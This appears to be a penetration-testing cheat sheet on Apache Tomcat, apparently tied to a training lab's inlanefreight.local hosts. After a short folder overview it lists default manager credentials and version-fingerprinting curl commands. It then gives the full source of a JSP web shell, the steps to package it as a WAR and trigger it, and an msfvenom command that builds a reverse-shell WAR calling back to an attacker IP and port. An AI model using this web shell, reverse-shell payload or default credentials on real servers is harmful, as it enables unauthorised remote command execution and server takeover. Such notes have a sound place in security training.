# Folder Structure
<img width="442" height="517" alt="image" src="https://github.com/user-attachments/assets/67ce3f5c-a6a1-488e-9028-3ccf2f0f8dc5" />

bin: stores scripts and binaries needed to start and run a Tomcat server.  
conf: folder stores various configuration files used by Tomcat.  
tomcat-users.xml file stores user credentials and their assigned roles.    
lib: holds the various JAR files needed for the correct functioning of Tomcat.  
logs and temp: store temporary log files.    
webapps: is the default webroot of Tomcat and hosts all the applications.   
work: acts as a cache and is used to store data during runtime.  

/webapps

<img width="742" height="451" alt="image" src="https://github.com/user-attachments/assets/084dae65-541f-44f2-ad4b-20f23f5dfd9c" />

# Default Credentials
Tomcat Manager & Host Manager
```
tomcat:s3cret
tomcat:tomcat
admin:admin
```
# Version Info
```
Server header in the HTTP response
curl -s http://app-dev.inlanefreight.local:8080/invalid
curl -s http://app-dev.inlanefreight.local:8080/docs/ | grep Tomcat 
```
# War File Upload
>Valid manager credentials can be used to upload a packaged Tomcat application (.WAR file) and compromise the application

cmd.jsp
```
<%@ page import="java.util.*,java.io.*"%>
<%
//
// JSP_KIT
//
// cmd.jsp = Command Execution (unix)
//
// by: Unknown
// modified: 27/06/2003
//
%>
<HTML><BODY>
<FORM METHOD="GET" NAME="myform" ACTION="">
<INPUT TYPE="text" NAME="cmd">
<INPUT TYPE="submit" VALUE="Send">
</FORM>
<pre>
<%
if (request.getParameter("cmd") != null) {
        out.println("Command: " + request.getParameter("cmd") + "<BR>");
        Process p = Runtime.getRuntime().exec(request.getParameter("cmd"));
        OutputStream os = p.getOutputStream();
        InputStream in = p.getInputStream();
        DataInputStream dis = new DataInputStream(in);
        String disr = dis.readLine();
        while ( disr != null ) {
                out.println(disr); 
                disr = dis.readLine(); 
                }
        }
%>
</pre>
</BODY></HTML>
```
zip -r backup.war cmd.jsp  
curl http://web01.inlanefreight.local:8180/backup/cmd.jsp?cmd=id

or 
```
msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.10.14.15 LPORT=4443 -f war > backup.war
```
